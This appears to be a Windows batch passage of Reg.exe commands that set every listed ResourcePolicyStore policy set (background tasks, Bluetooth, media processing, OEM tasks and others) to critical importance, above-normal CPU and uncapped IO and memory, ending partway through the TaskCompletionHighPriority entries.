Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\JumboForegroundAgent" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaBackgroundTaskCompletion" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaDefaultModernBackgroundTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaPrelaunchForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiDebugModeForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozen" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNCS" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenDNK" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiFrozenHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiModernForegroundLarge" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPaused" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedDNK" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausedHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LmaUiPausing" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningBluetooth" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningControlChannel" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\LongRunningSensor" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\MediaProcessing" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemBackgroundAgent" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\OemTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PendingDefaultPPLE" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PiP" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PreinstallTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PrelaunchForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\PushTriggerTask" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ResourceIntensive" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShareDataPackageHost" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\ShortRunningBluetooth" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
